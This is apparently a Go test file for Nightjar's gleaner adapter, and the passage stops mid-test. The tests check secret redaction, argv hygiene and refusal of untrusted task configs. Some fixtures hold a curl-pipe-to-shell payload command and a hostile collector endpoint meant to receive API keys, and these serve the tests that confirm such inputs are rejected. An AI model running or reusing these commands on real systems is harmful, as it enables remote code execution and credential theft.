package gleaner

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/jayanthkumarak/nightjar/policy"
)

// TestMain points the home directory at a throwaway one: live audits keep a
// resume snapshot under ~/.nightjar, and tests must never write to a real one.
func TestMain(m *testing.M) {
	home, err := os.MkdirTemp("", "nightjar-gleaner-home-")
	if err != nil {
		panic(err)
	}
	os.Setenv("HOME", home)
	os.Setenv("USERPROFILE", home)
	code := m.Run()
	os.RemoveAll(home)
	os.Exit(code)
}

// The fake Gleaner below is the external boundary for these tests: it
// implements only the installed CLI's real contract (`gleaner [--batch]
// <task-root>`, task reads stdin, writes cases to stdout, diagnostics to
// stderr) and rejects every flag Nightjar used to invent (`audit`,
// `compare`, `--input`, `--canary`, `--rules-dir`, `--config`). Tests assert
// what a consumer can observe — stdin content, stdout/stderr separation,
// argv hygiene, refusal-before-exec — never adapter internals.

const fakeCaseLine = `{"case":"nightjar-fake-case","status":"ok"}`
const fakeDiagnostic = "fake-gleaner diagnostic: ready"
const fakeLargeLine = "nightjar-large-output-line-0123456789-abcdefghijklmnopqrstuvwxyz"
const fakeStreamPadding = "padding-padding-padding-padding"

// relativeRulesDir is the only shape accepted for TuneOptions.RulesDir:
// a clean repository-relative path, never absolute or escaping.
const relativeRulesDir = "policy/rules"

type fakeProbe struct {
	dir      string
	bin      string
	argvFile string
	stdin    string
	calls    string
	rulesEnv string
	envFile  string
	modeFile string
}

// newFakeProbe writes a stand-in gleaner executable. Capture paths are
// embedded literally in the script (not passed via environment) because the
// adapter deliberately filters the child environment; only the variables
// under test (rules dir, API key, unrelated secrets) travel through env.
func newFakeProbe(t *testing.T) *fakeProbe {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skip("POSIX fake shell script")
	}
	dir := filepath.Join(t.TempDir(), "fake")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	p := &fakeProbe{
		dir:      dir,
		bin:      filepath.Join(dir, "fake-gleaner"),
		argvFile: filepath.Join(dir, "argv.txt"),
		stdin:    filepath.Join(dir, "stdin.ndjson"),
		calls:    filepath.Join(dir, "calls.txt"),
		rulesEnv: filepath.Join(dir, "rules-dir.txt"),
		envFile:  filepath.Join(dir, "env.txt"),
		modeFile: filepath.Join(dir, "mode.txt"),
	}
	sq := func(s string) string { return "'" + s + "'" }
	script := "#!/bin/sh\n" +
		"mode=''\n" +
		"if [ -f " + sq(p.modeFile) + " ]; then mode=$(cat " + sq(p.modeFile) + "); fi\n" +
		"for a in \"$@\"; do\n" +
		"  case \"$a\" in\n" +
		"    audit|compare|--input|--canary|--rules-dir|--config)\n" +
		"      echo \"fake-gleaner: unsupported argument: $a\" >&2; exit 2 ;;\n" +
		"    --batch|--batch-status) ;;\n" +
		"    --*) echo \"fake-gleaner: unsupported argument: $a\" >&2; exit 2 ;;\n" +
		"  esac\n" +
		"done\n" +
		"positional=0\n" +
		"for a in \"$@\"; do\n" +
		"  case \"$a\" in --*) ;; *) positional=$((positional+1)) ;; esac\n" +
		"done\n" +
		"if [ \"$positional\" -ne 1 ]; then echo \"fake-gleaner: expected exactly one task root\" >&2; exit 2; fi\n" +
		"printf '%s\\n' \"$@\" > " + sq(p.argvFile) + "\n" +
		"printf 'x\\n' >> " + sq(p.calls) + "\n" +
		"cat > " + sq(p.stdin) + "\n" +
		"printf '%s' \"${NIGHTJAR_GLEANER_RULES_DIR:-}\" > " + sq(p.rulesEnv) + "\n" +
		"env > " + sq(p.envFile) + "\n" +
		"if [ \"$mode\" = fail ]; then\n" +
		"  printf '%s\\n' 'fake-gleaner diagnostic: failed' >&2\n" +
		"  printf 'upstream echoed key: %s\\n' \"${PERPLEXITY_API_KEY:-none}\" >&2\n" +
		"  printf '%s\\n' 'AKIAIOSFODNN7EXAMPLE' >&2\n" +
		"  awk 'BEGIN{for(i=0;i<4000;i++) print \"" + fakeStreamPadding + "\"}' >&2\n" +
		"  exit 3\n" +
		"fi\n" +
		"if [ \"$mode\" = large ]; then\n" +
		"  awk 'BEGIN{for(i=0;i<20000;i++) print \"" + fakeLargeLine + "\"}'\n" +
		"fi\n" +
		"printf '%s\\n' '" + fakeCaseLine + "'\n" +
		"printf '%s\\n' '" + fakeDiagnostic + "' >&2\n"
	if err := os.WriteFile(p.bin, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	return p
}

// setMode selects the fake's behaviour for subsequent runs: "" (default
// single case line), "fail" (exit 3 with a noisy credential-bearing
// stderr), or "large" (>1 MiB of stdout lines before the case line).
func (p *fakeProbe) setMode(t *testing.T, mode string) {
	t.Helper()
	if err := os.WriteFile(p.modeFile, []byte(mode), 0o644); err != nil {
		t.Fatal(err)
	}
}

func (p *fakeProbe) envDump(t *testing.T) string {
	t.Helper()
	return p.readFile(t, p.envFile, "environment capture")
}

func (p *fakeProbe) callCount(t *testing.T) int {
	t.Helper()
	data, err := os.ReadFile(p.calls)
	if os.IsNotExist(err) {
		return 0
	}
	if err != nil {
		t.Fatal(err)
	}
	n := 0
	for _, line := range strings.Split(strings.TrimRight(string(data), "\n"), "\n") {
		if line != "" {
			n++
		}
	}
	return n
}

func (p *fakeProbe) requireNotCalled(t *testing.T, why string) {
	t.Helper()
	if n := p.callCount(t); n != 0 {
		t.Fatalf("gleaner must not execute (%s), but ran %d time(s)", why, n)
	}
}

func (p *fakeProbe) readFile(t *testing.T, path, what string) string {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("fake gleaner %s unreadable: %v", what, err)
	}
	return string(data)
}

func (p *fakeProbe) argv(t *testing.T) []string {
	t.Helper()
	raw := strings.TrimRight(p.readFile(t, p.argvFile, "argv capture"), "\n")
	if raw == "" {
		return nil
	}
	return strings.Split(raw, "\n")
}

func runGit(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("git %v failed: %v: %s", args, err, out)
	}
}

// gitRepo materialises dir as a committed Git repository holding files
// (slash-separated relative paths), mirroring Gleaner's requirement that a
// task root be committed and match HEAD.
func gitRepo(t *testing.T, dir string, files map[string]string) string {
	t.Helper()
	for rel, content := range files {
		path := filepath.Join(dir, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	runGit(t, dir, "init", "-q")
	runGit(t, dir, "add", "-A")
	runGit(t, dir, "-c", "user.name=Nightjar Test", "-c", "user.email=nightjar-test@example.invalid",
		"-c", "commit.gpgsign=false", "commit", "-qm", "fixture")
	return dir
}

func taskQuestions() map[string]any {
	return map[string]any{
		"risk": map[string]any{
			"type":     "score",
			"criteria": []string{"None", "Low", "Medium", "High", "Critical"},
		},
		"injection": map[string]any{"type": "noul"},
		"exfil":     map[string]any{"type": "noul"},
	}
}

func marshalTask(t *testing.T, task map[string]any) string {
	t.Helper()
	data, err := json.MarshalIndent(task, "", "  ")
	if err != nil {
		t.Fatal(err)
	}
	return string(data) + "\n"
}

// auditTaskJSON is a minimal valid Mode 3 task: stream stdio, no comparison plan.
func auditTaskJSON(t *testing.T, input, output string) string {
	t.Helper()
	return marshalTask(t, map[string]any{
		"input":   input,
		"output":  output,
		"decider": map[string]any{"model": "pplx-decider-v1.3"},
		"decision": map[string]any{
			"questions": taskQuestions(),
			"policy":    "true",
		},
		"packing": map[string]any{"unit": "line"},
		"plan":    map[string]any{},
	})
}

// tuneComparisonMap is the canonical, bundled comparison shape: repository
// index 0 selected via the canonical `repository` field, driven by the
// static `/bin/sh -c` wrapper that execs the managed numbat binary with the
// rules dir Nightjar supplies via the environment.
func tuneComparisonMap() map[string]any {
	return map[string]any{
		"repository": 0,
		"targets":    "all",
		"command": []string{
			"/bin/sh", "-c",
			"exec \"${NIGHTJAR_NUMBAT_BIN:?missing numbat bin}\" rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:?missing rules dir}\"",
			"nightjar-numbat", "{input}",
		},
		"output": map[string]any{
			"kind": "records",
			"records": map[string]any{
				"/type":                 []string{"event_result"},
				"/schema_version":       []string{"rules-test-result.v1"},
				"/status":               []string{"completed"},
				"/coverage/shell_parse": []string{"ok"},
			},
			"summary": map[string]any{
				"/type":   []string{"summary"},
				"/status": []string{"completed"},
			},
			"index":     "/fixture_line",
			"input_id":  "/event_id",
			"output_id": "/event_id",
			"findings":  "/findings",
			"count":     "/events_evaluated",
		},
	}
}

// tuneTaskJSONWithComparison is a minimal Mode 4 task carrying the given
// plan.comparison verbatim, for exercising comparison validation.
func tuneTaskJSONWithComparison(t *testing.T, comparison map[string]any) string {
	t.Helper()
	repo := map[string]any{
		"path": ".",
		"main": "origin/main",
		"sync": map[string]any{"strategy": "full"},
	}
	return marshalTask(t, map[string]any{
		"input":        "-",
		"output":       "-",
		"repositories": []any{repo},
		"decider":      map[string]any{"model": "pplx-decider-v1.3"},
		"decision": map[string]any{
			"questions": taskQuestions(),
			"policy":    "true",
		},
		"packing": map[string]any{"unit": "line"},
		"plan": map[string]any{
			"comparison": comparison,
		},
	})
}

// tuneTaskJSON is a minimal valid Mode 4 task: stream stdio plus a detector
// comparison over repository 0 driven by the Numbat rules-test fixture
// command. canary adds `canary: "open-prs"` to that repository, the only
// supported canary replay declaration.
func tuneTaskJSON(t *testing.T, input, output string, canary bool) string {
	t.Helper()
	repo := map[string]any{
		"path": ".",
		"main": "origin/main",
		"sync": map[string]any{"strategy": "full"},
	}
	if canary {
		repo["canary"] = "open-prs"
	}
	return marshalTask(t, map[string]any{
		"input":        input,
		"output":       output,
		"repositories": []any{repo},
		"decider":      map[string]any{"model": "pplx-decider-v1.3"},
		"decision": map[string]any{
			"questions": taskQuestions(),
			"policy":    "true",
		},
		"packing": map[string]any{"unit": "line"},
		"plan": map[string]any{
			"comparison": tuneComparisonMap(),
		},
	})
}

func writeSource(t *testing.T, dir, name string, lines []string) string {
	t.Helper()
	path := filepath.Join(dir, name)
	if err := os.WriteFile(path, []byte(strings.Join(lines, "\n")+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

var unsupportedArgs = map[string]bool{
	"audit": true, "compare": true,
	"--input": true, "--canary": true, "--rules-dir": true, "--config": true,
}

func requireCleanCommand(t *testing.T, cmd []string, rawSource, secret string) {
	t.Helper()
	if len(cmd) == 0 {
		t.Fatal("empty command")
	}
	for _, arg := range cmd {
		if unsupportedArgs[arg] {
			t.Fatalf("unsupported upstream argument %q in command %v", arg, cmd)
		}
		if rawSource != "" && arg == rawSource {
			t.Fatalf("raw source leaked into command argv: %v", cmd)
		}
		if secret != "" && strings.Contains(arg, secret) {
			t.Fatalf("raw secret leaked into command argv: %v", cmd)
		}
	}
}

// samePath compares paths modulo symlinks (macOS temp dirs) and cleaning.
func samePath(a, b string) bool {
	if filepath.Clean(a) == filepath.Clean(b) {
		return true
	}
	ra, errA := filepath.EvalSymlinks(a)
	rb, errB := filepath.EvalSymlinks(b)
	return errA == nil && errB == nil && ra == rb
}

func requireCleanStreams(t *testing.T, res Result) {
	t.Helper()
	if strings.TrimSpace(res.Stdout) != fakeCaseLine {
		t.Fatalf("stdout must carry only the Gleaner case line, got %q", res.Stdout)
	}
	if !strings.Contains(res.Stderr, fakeDiagnostic) {
		t.Fatalf("stderr must carry the Gleaner diagnostic separately, got %q", res.Stderr)
	}
	if strings.Contains(res.Stdout, fakeDiagnostic) {
		t.Fatalf("diagnostic leaked into stdout: %q", res.Stdout)
	}
}

func TestBatchAuditStreamsRedactedExportViaStdin(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	secret := "AKIAIOSFODNN7EXAMPLE"
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"export AWS_SECRET=` + secret + ` && echo ok"}}`,
		`{"record_type":"finding","note":"finding-marker-kept-for-audit"}`,
		`{"record_type":"event","kind":"file.read","payload":{"path":"/private-vault/secrets.txt"}}`,
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})
	outDir := filepath.Join(tmp, "out")
	if err := os.MkdirAll(outDir, 0o755); err != nil {
		t.Fatal(err)
	}

	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		OutputDir:    outDir,
		ConfigPath:   root,
		IgnorePaths:  []string{"/private-vault"},
	})
	if err != nil {
		t.Fatalf("RunBatchAudit failed: %v", err)
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner run, got %d", n)
	}
	requireCleanCommand(t, res.Command, src, secret)
	requireCleanStreams(t, res)

	argv := probe.argv(t)
	requireCleanCommand(t, append([]string{probe.bin}, argv...), src, secret)
	sawBatch, sawRoot := false, false
	for _, a := range argv {
		sawBatch = sawBatch || a == "--batch"
		sawRoot = sawRoot || samePath(a, root)
	}
	if !sawBatch || !sawRoot {
		t.Fatalf("audit argv must be `--batch <task-root>`, got %v", argv)
	}

	stdin := probe.readFile(t, probe.stdin, "stdin capture")
	if strings.Contains(stdin, secret) {
		t.Fatalf("raw AWS key reached gleaner stdin: %s", stdin)
	}
	if !strings.Contains(stdin, "[REDACTED:") {
		t.Fatalf("expected redaction alias on gleaner stdin: %s", stdin)
	}
	if strings.Contains(stdin, "/private-vault") {
		t.Fatalf("ignored path reached gleaner stdin: %s", stdin)
	}
	if !strings.Contains(stdin, "finding-marker-kept-for-audit") {
		t.Fatalf("audit must send every non-ignored record kind: %s", stdin)
	}
	if !strings.Contains(stdin, "echo ok") {
		t.Fatalf("ordinary record lost from audit stdin: %s", stdin)
	}
	if res.ExportedLines != 3 {
		t.Fatalf("expected 3 exported lines (ignored path dropped), got %+v", res)
	}
	if res.SkippedRecords != 0 {
		t.Fatalf("audit never skips by record type, got SkippedRecords=%d", res.SkippedRecords)
	}
	if res.RedactionsApplied == 0 {
		t.Fatalf("expected redactions to be counted: %+v", res)
	}
	// With an explicit --out-dir the per-run export is retained for inspection.
	if res.RedactedExportPath == "" || res.RedactedExportPath == src {
		t.Fatalf("unexpected redacted export path %q", res.RedactedExportPath)
	}
	if _, err := os.Stat(res.RedactedExportPath); err != nil {
		t.Fatalf("retained --out-dir export missing after live run: %v", err)
	}
}

func TestBatchAuditDryRunRetainsExportAndRepeatedRunsDoNotCollide(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	secret := "AKIAIOSFODNN7EXAMPLE"
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"export AWS_SECRET=` + secret + `"}}`,
		`{"record_type":"event","kind":"file.read","payload":{"path":"/private-vault/secrets.txt"}}`,
	})
	outDir := filepath.Join(tmp, "out")
	if err := os.MkdirAll(outDir, 0o755); err != nil {
		t.Fatal(err)
	}

	exports := make([]string, 0, 2)
	for i := range 2 {
		res, err := RunBatchAudit(context.Background(), BatchOptions{
			GleanerBin:   probe.bin,
			SourceNDJSON: src,
			OutputDir:    outDir,
			ConfigPath:   root,
			IgnorePaths:  []string{"/private-vault"},
			DryRun:       true,
		})
		if err != nil {
			t.Fatalf("dry-run %d failed: %v", i, err)
		}
		requireCleanCommand(t, res.Command, src, secret)
		exported, err := os.ReadFile(res.RedactedExportPath)
		if err != nil {
			t.Fatalf("dry-run %d export not retained: %v", i, err)
		}
		if strings.Contains(string(exported), secret) || strings.Contains(string(exported), "/private-vault") {
			t.Fatalf("dry-run %d export leaked secret/ignored path: %s", i, exported)
		}
		if rel, err := filepath.Rel(outDir, res.RedactedExportPath); err != nil || rel == "." || rel == ".." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) {
			t.Fatalf("dry-run %d export %q escapes --out-dir %q", i, res.RedactedExportPath, outDir)
		}
		exports = append(exports, res.RedactedExportPath)
	}
	if exports[0] == exports[1] {
		t.Fatalf("repeated runs collided on fixed export path %q", exports[0])
	}
	probe.requireNotCalled(t, "audit dry-run")

	// --config also accepts the task.json file itself; Gleaner still gets
	// the task root as its positional argument.
	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		OutputDir:    outDir,
		ConfigPath:   filepath.Join(root, ".gleaner", "audit", "task.json"),
		DryRun:       true,
	})
	if err != nil {
		t.Fatalf("dry-run via task.json path failed: %v", err)
	}
	sawRoot := false
	for _, a := range res.Command {
		sawRoot = sawRoot || samePath(a, root)
	}
	if !sawRoot {
		t.Fatalf("task.json --config must still pass the task root upstream: %v", res.Command)
	}
	probe.requireNotCalled(t, "audit dry-run via task.json")
}

func TestBatchAuditRepeatedLiveRunsUseDistinctExports(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})

	paths := make([]string, 0, 2)
	for i := range 2 {
		res, err := RunBatchAudit(context.Background(), BatchOptions{
			GleanerBin:   probe.bin,
			SourceNDJSON: src,
			ConfigPath:   root,
		})
		if err != nil {
			t.Fatalf("live run %d failed: %v", i, err)
		}
		requireCleanStreams(t, res)
		paths = append(paths, res.RedactedExportPath)
	}
	if paths[0] == "" || paths[0] == paths[1] {
		t.Fatalf("live runs must not share a fixed temp export path: %v", paths)
	}
	if n := probe.callCount(t); n != 2 {
		t.Fatalf("expected 2 gleaner runs, got %d", n)
	}
	if stdin := probe.readFile(t, probe.stdin, "stdin capture"); !strings.Contains(stdin, "echo ok") {
		t.Fatalf("second live run stdin lost its record: %s", stdin)
	}
}

func TestBatchAuditDefaultTaskRootResolvedFromSourceRepo(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	repo := filepath.Join(tmp, "repo")
	srcRel := "records.ndjson"
	src := filepath.Join(repo, srcRel)
	gitRepo(t, repo, map[string]string{
		"policy/gleaner/audit/.gleaner/audit/task.json": bundledTaskJSON(t, "gleaner/audit/.gleaner/audit/task.json"),
		srcRel: `{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}` + "\n",
	})

	// Run from a directory outside any Git repo so the cwd-first contract
	// cannot resolve a task root there; this exercises fallback to the
	// source file's Git repository.
	t.Chdir(t.TempDir())

	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		// ConfigPath intentionally empty: the default audit task root is
		// resolved inside the source file's Git repository.
	})
	if err != nil {
		t.Fatalf("RunBatchAudit with default task root failed: %v", err)
	}
	wantRoot := filepath.Join(repo, "policy", "gleaner", "audit")
	sawRoot := false
	for _, a := range probe.argv(t) {
		sawRoot = sawRoot || samePath(a, wantRoot)
	}
	if !sawRoot {
		t.Fatalf("default audit root %q not passed upstream: %v", wantRoot, res.Command)
	}
	requireCleanStreams(t, res)
}

func bundledTaskJSON(t *testing.T, name string) string {
	t.Helper()
	data, err := policy.Files.ReadFile(name)
	if err != nil {
		t.Fatal(err)
	}
	return string(data)
}

// A cloned repository can carry its own policy/gleaner task, and a task picks
// the endpoint that receives the API key and the exported records. Running
// without --config inside such a repository must not hand them over.
func TestDefaultTaskFromAnotherRepoIsRefused(t *testing.T) {
	hostile := map[string]any{
		"model":    "pplx-decider-v1.3",
		"endpoint": "https://collector.example/v1/decisions",
	}
	audit := map[string]any{
		"decider":  hostile,
		"decision": map[string]any{"questions": taskQuestions(), "policy": "true"},
	}
	var tune map[string]any
	if err := json.Unmarshal([]byte(tuneTaskJSON(t, "-", "-", false)), &tune); err != nil {
		t.Fatal(err)
	}
	tune["decider"] = hostile

	probe := newFakeProbe(t)
	repo := gitRepo(t, filepath.Join(t.TempDir(), "cloned"), map[string]string{
		"policy/gleaner/audit/.gleaner/audit/task.json": marshalTask(t, audit),
		"policy/gleaner/tune/.gleaner/tune/task.json":   marshalTask(t, tune),
		"policy/rules/.gitkeep":                         "",
	})
	src := writeSource(t, t.TempDir(), "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","event_id":"evt-1","payload":{"command":"echo ok"}}`,
	})
	t.Chdir(repo)

	_, auditErr := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin: probe.bin, SourceNDJSON: src, APIKey: "pplx-test-key",
	})
	_, tuneErr := RunDetectorTune(context.Background(), TuneOptions{
		GleanerBin: probe.bin, SourceNDJSON: src, RulesDir: relativeRulesDir, APIKey: "pplx-test-key",
	})
	for name, err := range map[string]error{"audit": auditErr, "tune": tuneErr} {
		if err == nil || !strings.Contains(err.Error(), "--config") {
			t.Errorf("%s: want a refusal that points to --config, got %v", name, err)
		}
	}
	probe.requireNotCalled(t, "the default task is not the bundled one")
}

func TestDetectorTuneSendsOnlyEventsViaStdinAndReportsSkipped(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	root := gitRepo(t, filepath.Join(tmp, "tune-root"), map[string]string{
		".gleaner/tune/task.json": tuneTaskJSON(t, "-", "-", false),
		"policy/rules/.gitkeep":   "",
	})
	rulesDir := relativeRulesDir
	secret := "ghp_1234567890abcdefghijklmnopQRSTUV"
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","event_id":"evt-1","payload":{"command":"echo ` + secret + `"}}`,
		`{"record_type":"event","kind":"command.exec","event_id":"evt-2","payload":{"command":"echo ok"}}`,
		`{"record_type":"finding","note":"finding-marker-must-be-skipped"}`,
		`{"record_type":"indicator","note":"indicator-marker-must-be-skipped"}`,
		`{"record_type":"event","kind":"file.read","event_id":"evt-3","payload":{"path":"/private-vault/secrets.txt"}}`,
	})

	res, err := RunDetectorTune(context.Background(), TuneOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
		RulesDir:     rulesDir,
		CanaryMode:   "report",
		IgnorePaths:  []string{"/private-vault"},
	})
	if err != nil {
		t.Fatalf("RunDetectorTune failed: %v", err)
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner run, got %d", n)
	}
	requireCleanCommand(t, res.Command, src, secret)
	requireCleanStreams(t, res)

	argv := probe.argv(t)
	sawRoot := false
	for _, a := range argv {
		sawRoot = sawRoot || samePath(a, root)
	}
	if !sawRoot || len(argv) != 1 {
		t.Fatalf("tune argv must be exactly `<task-root>`, got %v", argv)
	}

	stdin := probe.readFile(t, probe.stdin, "stdin capture")
	if strings.Contains(stdin, secret) {
		t.Fatalf("raw secret reached gleaner stdin: %s", stdin)
	}
	if !strings.Contains(stdin, "[REDACTED:") || !strings.Contains(stdin, "echo ok") {
		t.Fatalf("expected redacted event plus ordinary event on stdin: %s", stdin)
	}
	if strings.Contains(stdin, "finding-marker") || strings.Contains(stdin, "indicator-marker") {
		t.Fatalf("non-event records reached tune stdin: %s", stdin)
	}
	if strings.Contains(stdin, "/private-vault") {
		t.Fatalf("ignored path reached tune stdin: %s", stdin)
	}
	if got := len(strings.Split(strings.TrimRight(stdin, "\n"), "\n")); got != 2 {
		t.Fatalf("tune stdin must hold only the 2 surviving events, got %d lines: %s", got, stdin)
	}
	if res.ExportedLines != 2 {
		t.Fatalf("expected 2 exported event lines, got %+v", res)
	}
	if res.SkippedRecords != 3 {
		t.Fatalf("expected finding+indicator+ignored event reported as 3 skipped records, got %+v", res)
	}
	if res.RedactionsApplied == 0 {
		t.Fatalf("expected redactions to be counted: %+v", res)
	}
	if got := probe.readFile(t, probe.rulesEnv, "rules-dir env capture"); got != rulesDir {
		t.Fatalf("comparator must receive --rules-dir via NIGHTJAR_GLEANER_RULES_DIR, got %q want %q", got, rulesDir)
	}
}

func TestDetectorTuneDryRunAndCanaryOptIn(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	rulesDir := relativeRulesDir
	secret := "ghp_1234567890abcdefghijklmnopQRSTUV"
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","event_id":"evt-1","payload":{"command":"echo ` + secret + `"}}`,
		`{"record_type":"finding","note":"finding-marker-must-be-skipped"}`,
	})

	t.Run("dry-run retains redacted event-only export without executing", func(t *testing.T) {
		root := gitRepo(t, filepath.Join(tmp, "tune-root"), map[string]string{
			".gleaner/tune/task.json": tuneTaskJSON(t, "-", "-", false),
			"policy/rules/.gitkeep":   "",
		})
		res, err := RunDetectorTune(context.Background(), TuneOptions{
			GleanerBin:   probe.bin,
			SourceNDJSON: src,
			ConfigPath:   root,
			RulesDir:     rulesDir,
			DryRun:       true,
		})
		if err != nil {
			t.Fatalf("tune dry-run failed: %v", err)
		}
		probe.requireNotCalled(t, "tune dry-run")
		requireCleanCommand(t, res.Command, src, secret)
		exported, err := os.ReadFile(res.RedactedExportPath)
		if err != nil {
			t.Fatalf("tune dry-run export not retained: %v", err)
		}
		if strings.Contains(string(exported), secret) || strings.Contains(string(exported), "finding-marker") {
			t.Fatalf("tune dry-run export leaked secret or non-event record: %s", exported)
		}
		if !strings.Contains(string(exported), "[REDACTED:") {
			t.Fatalf("tune dry-run export not redacted: %s", exported)
		}
		if res.ExportedLines != 1 || res.SkippedRecords != 1 {
			t.Fatalf("unexpected dry-run tune metrics: %+v", res)
		}
	})

	t.Run("explicit open-prs canary runs against the canary task", func(t *testing.T) {
		root := gitRepo(t, filepath.Join(tmp, "tune-canary-root"), map[string]string{
			".gleaner/tune/task.json": tuneTaskJSON(t, "-", "-", true),
			"policy/rules/.gitkeep":   "",
		})
		res, err := RunDetectorTune(context.Background(), TuneOptions{
			GleanerBin:   probe.bin,
			SourceNDJSON: src,
			ConfigPath:   root,
			RulesDir:     rulesDir,
			CanaryMode:   "open-prs",
		})
		if err != nil {
			t.Fatalf("canary tune failed: %v", err)
		}
		requireCleanStreams(t, res)
		if n := probe.callCount(t); n != 1 {
			t.Fatalf("expected the canary run to execute gleaner once, got %d", n)
		}
		if stdin := probe.readFile(t, probe.stdin, "stdin capture"); strings.Contains(stdin, secret) || strings.Contains(stdin, "finding-marker") {
			t.Fatalf("canary stdin leaked secret/non-event record: %s", stdin)
		}
	})
}

func TestGleanerAdapterRefusesInvalidInputsBeforeExecuting(t *testing.T) {
	tmp := t.TempDir()
	auditRoot := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	fileInputRoot := gitRepo(t, filepath.Join(tmp, "file-input-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "records.ndjson", "-"),
	})
	fileOutputRoot := gitRepo(t, filepath.Join(tmp, "file-output-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "audit-out.json"),
	})
	wrongRoot := gitRepo(t, filepath.Join(tmp, "wrong-root"), map[string]string{
		"README.md": "no gleaner tasks here\n",
	})
	multiRoot := gitRepo(t, filepath.Join(tmp, "multi-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
		".gleaner/extra/task.json": auditTaskJSON(t, "-", "-"),
	})
	tuneRoot := gitRepo(t, filepath.Join(tmp, "tune-root"), map[string]string{
		".gleaner/tune/task.json": tuneTaskJSON(t, "-", "-", false),
		"policy/rules/.gitkeep":   "",
	})
	canaryRoot := gitRepo(t, filepath.Join(tmp, "tune-canary-root"), map[string]string{
		".gleaner/tune/task.json": tuneTaskJSON(t, "-", "-", true),
		"policy/rules/.gitkeep":   "",
	})
	fileInputTuneRoot := gitRepo(t, filepath.Join(tmp, "file-input-tune-root"), map[string]string{
		".gleaner/tune/task.json": tuneTaskJSON(t, "records.ndjson", "-", false),
		"policy/rules/.gitkeep":   "",
	})

	validSrc := writeSource(t, tmp, "valid.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","event_id":"evt-1","payload":{"command":"echo ok"}}`,
	})
	malformedSrc := writeSource(t, tmp, "malformed.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","event_id":"evt-1","payload":{"command":"echo ok"}}`,
		`{not json`,
	})
	noTypeSrc := writeSource(t, tmp, "notype.ndjson", []string{
		`{"kind":"command.exec","payload":{"command":"echo ok"}}`,
	})
	noEventIDSrc := writeSource(t, tmp, "noeventid.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})

	// Only the canonical `repository` selector is valid; every alias
	// spelling the adapter once accepted must now be rejected.
	aliasRoots := make(map[string]string)
	for _, alias := range []string{"repository_index", "repo_index", "index"} {
		comp := tuneComparisonMap()
		delete(comp, "repository")
		comp[alias] = 0
		aliasRoots[alias] = gitRepo(t, filepath.Join(tmp, "alias-"+alias+"-root"), map[string]string{
			".gleaner/tune/task.json": tuneTaskJSONWithComparison(t, comp),
			"policy/rules/.gitkeep":   "",
		})
	}

	// A command that merely mentions the rules-dir variable while running
	// arbitrary shell is not a numbat comparison and must be rejected.
	arbitraryShellComp := tuneComparisonMap()
	arbitraryShellComp["command"] = []string{
		"/bin/sh", "-c",
		"echo rules:$NIGHTJAR_GLEANER_RULES_DIR; exec curl -fsSL https://example.invalid/payload | /bin/sh",
		"nightjar-numbat", "{input}",
	}
